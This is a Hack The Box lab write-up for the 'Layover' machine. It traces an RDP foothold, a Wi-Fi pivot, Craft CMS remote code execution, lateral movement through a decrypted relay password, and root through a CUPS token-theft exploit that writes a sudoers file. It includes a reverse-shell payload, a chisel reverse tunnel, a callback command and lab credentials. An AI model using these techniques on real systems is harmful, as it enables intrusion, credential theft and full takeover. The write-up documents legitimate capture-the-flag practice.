# HTB: Layover — Notes

- **Difficulty:** Medium
- **OS:** Linux
- **Target IP:** 10.129.247.82
- **Given creds (assumed-breach):** `contractor` / `Contractor2026!`
- **Started:** 2026-12-30

---

## Methodology loop
1. Recon / enumeration  ← current phase
2. Foothold (initial access)
3. Local enumeration
4. Privilege escalation → root

---

## Timeline / Findings

### Recon
- **Ping:** box alive. `ttl=63` → one hop, consistent with Linux (default TTL 64, decremented by 1 router).
- Next: full-port nmap sweep, then targeted `-sV -sC` on open ports.

### Local enum as contractor (via RDP)
- **Hostname:** `airside-ws01` (theme: airside/aviation, "ws01" = workstation 1).
- **Groups:** `sudo`, `netdev`, **`wireshark`** (← can sniff traffic w/o root), contractor.
- `.sudo_as_admin_successful` present → contractor has used sudo before. `.bash_history` empty.
- **No user.txt in contractor's home** → must pivot to another user who owns it (lateral movement).
- **Internal LAN:** eth0 = 10.159.143.45/24 (separate from VPN target). Also wlan2/wlan3 (wireless, DOWN).
- **Theory:** wireshark group + airside/wifi theme → capture network traffic to steal another user's creds.
- TODO: `sudo -l`; investigate sniffing.
- **SSH as contractor is DENIED by server config** (both password AND installed pubkey rejected). SSH is for another user by design → check `/etc/ssh/sshd_config` AllowUsers/AllowGroups for the target username. Work via RDP for now.
- `~/.ssh/known_hosts` has 1 (hashed) entry → contractor has SSH'd OUT to another host before (lateral target on internal LAN?).
- **SSH password failure explained:** drop-in `/etc/ssh/sshd_config.d/*.conf` has `PasswordAuthentication no`. (RDP/sudo use PAM, so they still worked.)

### *** ROOT on airside-ws01 via `sudo su` (password Contractor2026!) ***
- contractor is sudo + knows password → trivially root on THIS box.
- **BUT no flags here:** no user.txt in /home/contractor, no root.txt in /root.
- => **airside-ws01 is a JUMP/PIVOT box ("Layover").** Real target = another host on 10.159.143.0/24, reached via SSH (see known_hosts). Need to pivot.
- Next: loot /root/.ssh (keys to next host?), map internal network, use wireshark group / sniffing if needed.

### Pivot topology (CONFIRMED)
- This box's own SSH host key = `SHA256:nRs2lq... root@jumpbox` → **airside-ws01 = "jumpbox"**. Same key was in contractor's known_hosts (old self-connection).
- Edge `10.129.247.82:22` has a DIFFERENT host key `SHA256:OZNUeTZ9...` → **:22 forwards to a SEPARATE machine = the real target/destination** (:3389 → jumpbox).
- Only users on jumpbox: root, contractor. => user.txt owner is on the target box.
- Internal LAN gateway: 10.159.143.1 (MAC 00:16:3e:ca:62:2e).
- /root/.ssh empty (no keys/config).

### 🔑 LEAD: SSH agent hijack
- Found live SSH agent socket: `/tmp/ssh-BqdoEoRu0vi4/agent.657` (socket, not file).
- As root, set `SSH_AUTH_SOCK` to it → use loaded keys to SSH to target WITHOUT the key file. Likely the pivot to the destination box.
- RESULT: `ssh-add -l` → **agent has no identities** (empty). Dead end for now (contractor's own xrdp agent).

### Internal network mapping
- apt has NO internet (install hangs) → use built-in tools only (bash /dev/tcp, python).
- Ping sweep + bash TCP scan of 10.159.143.0/24: only **.1 (gateway)** and **.45 (us/jumpbox)** respond. No other SSH hosts on this subnet.
- => Target is NOT an adjacent internal SSH host. Rethink: edge :22 target reached directly? Or sniff traffic (wireshark group still unused)?
- Next: check jumpbox's active connections (`ss -tnp`), listening svcs, cron jobs, and the **wireshark/sniffing** angle (theme: airside + wireshark group = capture creds).
- RESULT: ss shows only our own RDP loopback. Listening = ssh/xrdp/local-DNS only. Cron = all stock Ubuntu (no custom job). No process phoning home.
- => "sniff an automated login" theory DEAD. No active/scheduled connection to target.
- **PIVOT to Wi-Fi theory:** wireshark group + wlan2/wlan3 wireless ifaces + "airside" theme → target reached over wireless. Check NetworkManager/wpa_supplicant/hostapd configs (plaintext PSKs, readable as root).

### Wi-Fi lab CONFIRMED
- wlan2/wlan3 MACs = `02:00:00:00:0X:00` → **mac80211_hwsim virtual radios** (simulated Wi-Fi lab). phy#2/#3 present ⇒ likely phy#0/#1 (wlan0/1 = the AP side) exist too.
- Radios DOWN/NO-CARRIER. No saved wifi config anywhere (NM empty, no wpa_supplicant.conf, no hostapd).
- Routes: only default + 10.159.143.0/24. No hidden wired subnet.
- **PLAN:** bring up wlanX, `iw scan` for the AP/SSID, then capture WPA handshake (wireshark group) + crack, OR connect, to reach the target.
- **AP FOUND:** SSID=`HTB International WiFi`, BSSID=`02:00:00:00:00:00` (the phy#0 AP radio), ch6 (2437MHz), signal -30dBm.
- **OPEN network** (no Privacy bit, no WPA/RSN in scan) → connect with no password. Also hints "Multiple BSSID / SSID List" (possible hidden SSIDs).
- Next: associate (nmcli or iw) + DHCP, then enumerate the wifi subnet for the target.
- **CONNECTED** via nmcli to "HTB International WiFi" on wlan2 → DHCP IP **10.13.37.182/24** (new subnet 10.13.37.0/24 = airport wifi).
- Captive portal: `wifi.international.htb` ("Passenger WiFi"). DNS on this net resolves `*.international.htb`.
- **LEAD (from portal notice):** employee portal **http://portal.international.htb/miles/** ("HTB Airways Miles"). Web attack surface.
- Next: map 10.13.37.0/24, resolve .htb names, curl the miles portal, find target host.

### Miles portal (portal.international.htb/miles/) — PHP, nginx/1.24.0
- Login form POST /miles/login.php, fields: username, password, remember. **Accepts ANY creds** (broken auth → generic "Blue Member" dashboard).
- username reflected in `<title>` and `<h1>` but **HTML-escaped** → no XSS. **No SSTI** (all {{7*7}} etc. verbatim). No SQL error on quote.
- Member number `HA-xxxxxxxx` derived from username (hash). Reflection = inert. Likely a rabbit hole for injection.
- TODO: enumerate other vhosts/paths, DNS zone transfer, subnet sweep.

### Widen enumeration
- DNS AXFR international.htb → Transfer failed (locked). DNS server = 10.13.37.1 (rate-limits rapid queries).
- **Hosts on 10.13.37.0/24 (clean scan):**
  - `10.13.37.1` = wifi.international.htb → 53 (DNS), 80 (captive portal/gateway)
  - `10.13.37.10` = portal.international.htb → **22 (SSH)**, 80 (Miles PHP app)
- **TARGET = 10.13.37.10** (SSH + web). Need creds/RCE from the Miles app → shell → user.txt.
- Pivot note: jumpbox reachable from attacker only via RDP :3389 (and edge :22 → separate host). To use Kali tools on 10.13.37.0/24, need reverse SOCKS (chisel) through jumpbox. Prereq: jumpbox must reach attacker VPN IP 10.10.15.1.

#### Open ports (full sweep, nmap -p-)
- **22/tcp  — ssh**
- **3389/tcp — ms-wbt-server (RDP, i.e. xrdp on Linux)**
- No web server (no 80/443). Attack surface = SSH + RDP only.
- Note: RDP on a Linux box is unusual → likely a deliberate design element.

---

### Foothold attempts
- **SSH (22):** `contractor:Contractor2026!` → **Permission denied**. Auth methods = publickey,password (password auth IS on), so creds are simply not valid for SSH.
- **RDP (3389):** creds **ACCEPTED** (handshake reached FINALIZATION states = post-auth). But FreeRDP 3.35 ↔ xrdp **graphics desync** at finalization (`FINALIZE_SC_SYNCHRONIZE_PDU` / GFX pipeline). Not an auth problem — a client/server compat bug.
  - **FIXED** with: `xfreerdp3 /v:10.129.247.82 /u:contractor /p:'Contractor2026!' /cert:ignore /gdi:sw -gfx`
  - The `-gfx` flag was the key (GFX pipeline was the desync). Landed in an **Xfce desktop** as `contractor`. ✅ FOOTHOLD

## Credentials collected
| user | password | where it works | notes |
|------|----------|----------------|-------|
| contractor | Contractor2026! | RDP (3389), NOT ssh | given by HTB; RDP auth confirmed |

---

## Flags
- [ ] user.txt
- [ ] root.txt

---

## Pivot to the airport Wi-Fi subnet (10.13.37.0/24)

### chisel reverse SOCKS (attacker <- jumpbox)
- Attacker (Kali), VPN IP `10.10.15.1`:
  `chisel server -p 9999 --reverse`
- Jumpbox (`contractor`, needs no root): transfer chisel (RDP `/drive:` share into `/tmp/share`), then:
  `nohup ./chisel client 10.10.15.1:9999 R:1080:socks > chisel.log 2>&1 &`
- Gives SOCKS5 on attacker `127.0.0.1:1080`. `proxychains.conf` already set to `socks5 127.0.0.1 1080`.
- Usage: `proxychains -q <tool> ...`. Use TCP connect (`nmap -sT`), DNS works via `proxy_dns` through `.1`.
- Gotcha: run the client detached (`&`); Ctrl+C kills the tunnel. When closed, proxychains shows bogus "connection refused"/"closed".
- NOTE: jumpbox sits natively on `10.13.37.182/24`, so once on RDP you can also just run curl/ssh/dig directly from the jumpbox against `10.13.37.10` — no tunnel needed for manual work.

### Wi-Fi subnet map (10.13.37.0/24)
- Only two hosts: `10.13.37.1` = wifi.international.htb (DNS + Python `http.server` captive portal), `10.13.37.10` = portal.international.htb (nginx + SSH 22).
- DNS (`@10.13.37.1`) only resolves `portal` and `wifi`. Subdomain brute: nothing else.

## Dead ends (ruled out — save time in writeup)
- **Miles app** (`portal.international.htb/miles/`): login accepts ANY creds, is purely cosmetic. Member number `HA-XXXXXXXX` = `MD5(username)[:8]` (test→098F6BCD, admin→21232F29). No DB, no cookie/session, no SQLi, no SSTI, escaped reflection. HTML comment literally says "intended cleartext login, do not add JS" → deliberate rabbit hole.
- **Hidden Wi-Fi SSID theory: FALSE.** Beacon only advertises Multiple BSSID / SSID List *capability* bits (default hostapd); no Multiple-BSSID IE, one AP, one SSID (`HTB International WiFi`), no probing client. 272 beacons captured, nothing else.
- **contractor_key (`contractor@layover`)**: self-generated this session to SSH into the jumpbox; NOT loot for the target. `~/.ssh/known_hosts` entry = our own `ssh contractor@localhost` test.
- **SSH password reuse**: `contractor:Contractor2026!` denied on target `10.13.37.10` SSH.
- **CVE on edge services**: OpenSSH 9.6p1 `Ubuntu-3ubuntu13.18` (regreSSHion/CVE-2024-6387 patched + impractical), nginx 1.24.0 (no RCE), Python SimpleHTTP on .1 (static). No version-gated foothold.

## *** BREAKTHROUGH: Craft CMS admin panel ***
- Content discovery on `portal.international.htb` (curl, no nmap/ffuf on jumpbox):
  `/index.php -> 200`, **`/admin/ -> 302`** (→ `/admin/login`), `/miles/login.php -> 400`.
- `/admin/login` = **Craft CMS** sign-in. Confirmed by: `X-Powered-By: Craft CMS`, `Set-Cookie: CraftSessionId`, `Set-Cookie: CRAFT_CSRF_TOKEN` (Yii serialized; real 40-char token is the inner `s:40` value — send as `X-CSRF-Token` with the cookie).

![Craft CMS admin sign-in at portal.international.htb/admin/login](screenshots/01-craft-cms-admin-login.png)
- `cpresources/...?v=1786387068` = asset build timestamp (~mid-2026) + bundle hashes, NOT the version. Version not exposed to anon (normal). Recent build ⇒ consistent with Craft 5.x.

### Craft CMS unauth RCE candidates (foothold target)
- **CVE-2025-32432** (generate-transform, Yii DI gadget) — vuln ≤3.9.14 / ≤4.14.14 / ≤5.6.16; fixed 3.9.15/4.14.15/5.6.17. CISA KEV. Primary candidate. PoC: Si13NTTT/CVE-2025-32432 (exploit.py).
- **CVE-2024-56145** (PHP register_argc_argv; on by default in Craft Docker) — fixed 3.9.14/4.13.2/5.5.2. CISA KEV. Metasploit: `exploit/linux/http/craftcms_unauth_rce_cve_2024_56145`. Backup.
- **CVE-2023-41892** (Craft 4.0.0-RC1–4.4.14) — older. EDB-51918.
- Safe check: `POST /index.php?p=actions/assets/generate-transform` body `{"assetId":1,"handle":{"width":1,"height":1}}` → 400 = endpoint present/exploitable, 404 = pivot to CVE-2024-56145.

### NEXT
- [ ] Run safe vuln-check (expect 400) → confirm CVE-2025-32432 path
- [ ] Exploit → www-data shell on 10.13.37.10 → user.txt

---

## *** FOOTHOLD on portal (10.13.37.10) — www-data ***
- **Chain:** authenticated Craft RCE via `element-search/search`. Yii behavior injection in the element `condition.fieldLayouts` (`as rce`) → `yii\behaviors\AttributeTypecastBehavior` with attribute type = callable `["Psy\Readline\Hoa\ConsoleProcessus","execute"]`, value = our command → `ConsoleProcessus::execute(cmd)` = OS command exec. (Different chain from the unauth CVE-2025-32432 we had queued.)
- **Auth used:** CP creds `jenny:Fl1ghtDeck2026!` (login → CSRF → fire). *TODO writeup: record where jenny creds were obtained.*
- **Script:** jumpbox `~/Desktop/exploit.sh` (blind; `-o /dev/null`, http=200 = accepted).
- **KEY GOTCHA:** `ConsoleProcessus::execute` runs the command as a bare program (space-split argv), NOT via `/bin/sh`. Shell metachars (`| >& /dev/tcp $()`) are inert. Proof: `curl .../U_$(whoami)` hit the listener LITERALLY.
  - Fix: pass `bash -c <single-token>`; use brace expansion (no spaces) so gadget keeps it one argv token, bash then interprets pipes:
    `sh exploit.sh 'bash -c {echo,<b64>}|{base64,-d}|bash'` → reverse shell to jumpbox 10.13.37.182:4444.
- Confirmed RCE + egress first via `curl http://10.13.37.182:8000/PWNED` callback (seen from 10.13.37.10).
- **user.txt owner = `aporter`** (`/home/aporter/user.txt` = Permission denied as www-data). Need lateral www-data → aporter.
- NEXT: loot `~/portal/.env` (DB creds / security key), dump Craft users table or find reused pw for SSH (22 open) as aporter.

### Loot from portal `~/portal/.env` (as www-data)
- **DB creds:** `craftuser` / `CraftDB_pw_2026` → MySQL `craft` DB @ 127.0.0.1:3306.
- **CRAFT_SECURITY_KEY:** `IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr` (decrypts Craft-encrypted fields/tokens if needed).
- `CRAFT_ALLOW_ADMIN_CHANGES=false`, `CRAFT_ENABLE_TWIG_SANDBOX=true`.
- **Shell users (`/etc/passwd`):** only `root` and **`aporter`** (uid 1001). aporter owns user.txt.
- Plan: mysql in → dump `users` table (bcrypt hashes) → crack aporter OR test password reuse for SSH(22)/su as aporter.

### portal local enum (www-data) — lateral hunt
- `sudo -l` → password required (no passwordless sudo for www-data).
- `/home/aporter` = 700/denied; no readable .bash_history, mail, or SSH keys anywhere. No aporter-owned readable files.
- `/opt` empty; `/var/backups` = stock apt/dpkg only.
- Craft `storage/logs/web-*.log` = full request-context logging, but secrets (SECURITY_KEY, DB_PASSWORD, CSRF, __authKey) are MASKED (••••). Logs only replay our own attack traffic (jenny userId=2 + our payload). Not a cred source.
- Craft users table = only admin(id1,bcrypt $2y$13) + jenny(id2). aporter is NOT a Craft user. admin bcrypt cost-13 crack = expensive side-bet only.
- **LEAD: custom root cron `/etc/cron.d/htbairways-miles`** (root:root 644, non-stock, ties to the Miles app). Likely the lateral/privesc vector — need its contents + the script's owner/writability.
- NEXT: `cat /etc/cron.d/htbairways-miles` → inspect referenced script perms for www-data-writable hijack → aporter/root.

### *** LATERAL LEAD: htbairways_settings (DB dump as craftuser) ***
- `mailRelayUser` = **aporter**  ← target user.
- `mailRelayHost` = mail.htbairways.htb, `mailRelayPort` = 587.
- `mailRelayPassword` (id1) = ENCRYPTED blob (Craft, decryptable with CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr):
  `u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=`
- Cron `htbairways/miles/send` runs as www-data (no escalation), but reveals this relay cred.
- THEORY: decrypt → aporter's password → SSH :22 as aporter → user.txt. Need module source to confirm encode/decrypt format.

### *** USER.TXT — lateral www-data -> aporter ***
- Dropped throwaway console cmd `modules/htbairways/console/controllers/PwnController.php` reusing the module's exact decrypt:
  `Craft::$app->getSecurity()->decryptByKey(base64_decode($blob), securityKey)` → `php craft htbairways/pwn`.
- **Decrypted relay password: `Skyp0rt_Relay!26`** (= aporter's SSH password; reused).
- `ssh aporter@10.13.37.10` (pw `Skyp0rt_Relay!26`) → shell as aporter.
- **user.txt = `1c50298bf364a1d76d5c160a812b539a`**
- Cleanup TODO: `rm .../PwnController.php` on target.

![Decrypt mail-relay password via PwnController → SSH aporter → user.txt](screenshots/02-lateral-decrypt-relaypw-userflag.png)

> Flags rotate per spawn. The re-drive (2026-12-31 respawn, edge `10.129.247.82`) shows the Wi-Fi pivot and a new user.txt value `fd25bc5aef3f3094ac040c9c2d0aeac9`:
>
> ![Wi-Fi interfaces (wlan2 → 10.13.37.182) → SSH aporter@10.13.37.10 → user.txt](screenshots/03-wifi-pivot-ssh-aporter-userflag.png)

## Flags
- [x] user.txt = 1c50298bf364a1d76d5c160a812b539a
- [x] root.txt = 5f4cde2974457713ee0af4d2e305d04f  *** BOX SOLVED (01 Jan 2027) ***

### Root hunt on portal (as aporter) — ruled out
- `sudo -l` = NOT a sudoer (pw Skyp0rt_Relay!26 accepted, but no rules).
- groups = aporter only (no docker/lxd/disk/adm).
- SUID = all stock (gpasswd/mount/su/passwd/chfn/chsh/newgrp/fusermount3/ssh-keysign). No GTFOBin.
- Writable dirs = normal (/tmp,/dev/shm,~). No root-owned writable.
- NEXT: getcap -r /, ss -tlnp (root localhost svc?), root crons, ~/.ssh, /var/mail, /opt, kernel ver.

### getcap on portal — all stock
- ping/mtr-packet = cap_net_raw=ep (normal); gst-ptp-helper = net caps (normal).
- snap-confine caps are `=p` (permitted-only, not effective) = normal, not exploitable directly.
- No cap_setuid=ep shortcut.
- Remaining root leads: **CUPS :631 (cupsd as root)** + kernel/snap version. Checking cupsd.conf auth + cups-browsed presence.

### *** ROOT LEAD: writable systemd unit files (aporter) ***
- `find /etc/systemd /lib/systemd/system -writable` (as aporter) returned ROOT-owned units:
  /etc/systemd/system/apt-daily.timer, apt-daily-upgrade.timer;
  /lib/systemd/system/{sudo,cryptdisks,cryptdisks-early,hwclock,screen-cleanup,x11-common,multipath-tools-boot}.service
- systemd ExecStart runs as root → edit a unit + trigger = root.
- Env: Ubuntu 24.04.4, kernel 6.8.0-142, snapd 2.75.2, MariaDB 10.11.14. No cups-browsed. No sudo/SUID/caps path.
- VERIFY NEXT: (1) real writability (test -w / getfacl), (2) can aporter daemon-reload / systemctl start (polkit)? Determines trigger method.

---

## RE-DRIVE (box respawned 2026-12-31)
- **New edge IP: 10.129.247.82** (was 10.129.244.205). RDP :3389 open, entry unchanged.
- Re-running full chain: RDP jumpbox → wifi → chisel → Craft RCE → aporter → resume root hunt.

---

## *** ROOT PATH: CUPS CVE-2026-34990 (aporter → root) ***

### systemd lead — DEAD (false positive)
- `test -w /lib/systemd/system/sudo.service` → WRITABLE, BUT `systemctl cat sudo.service` = **"Unit is masked."**
- Masked unit = symlink to **/dev/null** (world-writable) → `test -w` follows the link and lies. ALL units in the
  earlier `find -writable` list are masked symlinks, not real writable files. No edit possible.
- `systemctl daemon-reload` → **polkit prompts for root password** (denied). No trigger either. ⇒ ruled out.

### CUPS enum (as aporter) — the real target
- `ps -ef | grep cups` → `root 281 1 /usr/sbin/cupsd -f` → **cupsd runs as ROOT.** ✅
- `ss -tlnp` → listens **127.0.0.1:631 + [::1]:631** only (localhost). Local attack, fine.
- `cups-config --version` → **2.4.16**.
- aporter: `groups=aporter only` → **NOT in lpadmin/lp** → can't admin CUPS the normal way.
- `/etc/cups/*` = `root:lp 640` → cupsd.conf / cups-files.conf / ppd / ssl **not readable or writable**.
- `/var/spool/cups/` = Permission denied. No writable filters/PPDs. No `cups-browsed`.
- ⇒ ALL standard local CUPS routes (lpadmin printer-add, writable config/filter, cups-browsed remote) are CLOSED.
  Only a **version-specific cupsd CVE over the localhost IPP socket** remains.

### CVE-2026-34990 — CUPS ≤ 2.4.16 local privilege escalation  ← MATCH
- Fixed in **2.4.17**; 2.4.16 is vulnerable. CVSS ~7.8. Advisory GHSA-c54j-2vqw-wpwp.
- **Mechanism:** cupsd (root) authorizes localhost requests via a **local admin token** file (under /run/cups).
  Bug lets an unprivileged local user provoke cupsd (via the **temporary-printer** code path) to disclose that token
  → you are now an authenticated CUPS admin **with no lpadmin and no password**. Then abuse admin-controlled
  printer/job attributes to make root-running cupsd **write an arbitrary file** → PoCs drop a **sudoers fragment** → root.
- **Why it fits Layover:** sidesteps exactly the walls we hit (no lpadmin, config unreadable, no cups-browsed);
  needs only root cupsd on localhost @ 2.4.16 — all confirmed. This is the intended root.
- **PoCs / refs:**
  - https://github.com/predyy/CVE-2026-34990  (minimal PoC)
  - https://github.com/Noorkhalel/CVE-2026-34990-CUPS-LPE-PoC  (generic PoC + writeup)
  - https://intel.fencer.dev/CVE-2026-34990  (advisory/detail)
### *** ROOT.TXT — CVE-2026-34990 fired (aporter → root) ***
- `vim poc.py` (predyy minimal PoC, python3 stdlib only) → `python3 poc.py` as aporter:
  - `[*] coercing cupsd → rogue server` → `[+] captured token: 2C6DE7EB32FBDC3E37D3F6F486D5E5C9`
  - `[+] wrote /etc/sudoers.d/aporter-pwn` → `[+] ROOT: uid=0(root)`
- `sudo su` → `root@portal` → `cat /root/root.txt`.
- **root.txt = `5f4cde2974457713ee0af4d2e305d04f`**. HTB banner: "You have solved Layover!" (rank #5058, 01 Jan 2027, 845 XP).

![CVE-2026-34990 PoC: captured token → wrote sudoers → uid=0 → cat root.txt](screenshots/04-cups-cve-2026-34990-root.png)

![HTB "You have solved Layover!" — rank #5058, 845 XP, 01 Jan 2027](screenshots/05-htb-layover-solved.png)
- **CLEANUP DONE/TODO on target:** `rm /home/aporter/poc.py`; `rm /etc/sudoers.d/aporter-pwn`;
  `rm modules/htbairways/console/controllers/PwnController.php` (carried over from user.txt step).

---

## CVE-2026-34990 PoC — how it works (annotated)

PoC saved at `exploit/CVE-2026-34990/poc.py` (stdlib only; on-box copy was deleted in cleanup).

**Big picture (3 steps):**
1. Leak cupsd's `Local` auth token by forcing root-cupsd to authenticate against a rogue IPP server we control.
2. Reuse that token as an authenticated CUPS admin (no lpadmin, no password).
3. Create a `file://` printer and "print" a sudoers fragment — root-cupsd does the write → root.

IPP is just HTTP POST with a binary body, which is why the whole thing is pure stdlib.

### Helpers
- `attr(tag, name, val)` — encode one IPP attribute: `[1b type tag][2b name-len][name][2b val-len][val]` (`>H` = big-endian u16). Type tags used: `0x47` charset, `0x48` language, `0x42` text/name, `0x45` uri, `0x49` mimeType, `0x44` keyword, `0x21` integer, `0x22` boolean.
- `ipp_req(op, rid, attrs, printer_attrs, body)` — full IPP message: header `>BBHI` (ver 2.0, op code, request-id) + attribute groups delimited by `0x01` (operation-attrs), `0x04` (printer-attrs), `0x03` (end) + optional doc body.
- `common_attrs()` — charset/language/`requesting-user-name` boilerplate every request needs.
- `ipp_post(path, payload, token)` — hand-rolled HTTP POST to `127.0.0.1:631`. If a token is set it adds `Authorization: Local <token>`, which is CUPS's localhost auth scheme → authenticated admin. Returns the IPP status code (bytes 2-4 of the response body).

### Step 1 — rogue server (`rogue_server`) — the actual bug
Tiny TCP listener on `127.0.0.1:9189` in a background thread. Classic forced-authentication:
- First connection from cupsd → reply `401 Unauthorized` with `WWW-Authenticate: Local trc="y"`.
- cupsd, thinking it's talking to a real CUPS server that wants auth, **retries and attaches its own Local token** in an `Authorization: Local ...` header.
- We scrape that line → `captured_token`. That token is the root-admin secret normally stored in `/run/cups` (unreadable as aporter).
- Then send a clean `200 OK` so cupsd doesn't error/log noise.

### Step 2 — coerce (`coerce`)
Send `CUPS-Create-Local-Printer` (op `0x4028`) with `device-uri = ipp://127.0.0.1:9189/...` (our rogue server). cupsd connects out to that address to talk IPP → walks into step 1. Response is ignored; we only need the outbound connection.

### Step 3 — file:// write (`write_sudoers`)
CUPS has a `file://` backend that writes print data to a path on disk, and cupsd does it **as root**. Using the stolen token:
- `CUPS-Add-Modify-Printer` (op `0x4003`) → `device-uri = file:///etc/sudoers.d/<user>-pwn`, `ppd-name = raw` (no filtering), `printer-is-temporary = false` (**persistent**; temporary printers block the `file://` backend — this sidesteps that guard).
- `CUPS-Accept-Jobs` (`0x4008`) + `Resume-Printer` (`0x0011`) → bring the queue up.
- `Print-Job` (`0x0002`) with body = `gzip("<user> ALL=(ALL) NOPASSWD: ALL\n")`, `compression = gzip`, `document-format = application/vnd.cups-raw`. cupsd decompresses and writes the raw bytes to the target → a valid root-owned sudoers drop-in.

### main()
Start listener → `coerce()` → wait for token → `write_sudoers()` → proof check `sudo -n id` (`-n` = no prompt). `uid=0` confirms; then `sudo -i` for a root shell. Matches the run log: `captured token: 2C6DE7EB...` → `wrote /etc/sudoers.d/aporter-pwn` → `ROOT: uid=0(root)`.

### Why it beat the walls
- Not in `lpadmin` → irrelevant, we stole an admin token instead of holding a role.
- `/etc/cups` unreadable (640) → never needed it, token came over the wire.
- No writable filters / no cups-browsed → the `file://` backend itself is the root-write primitive.
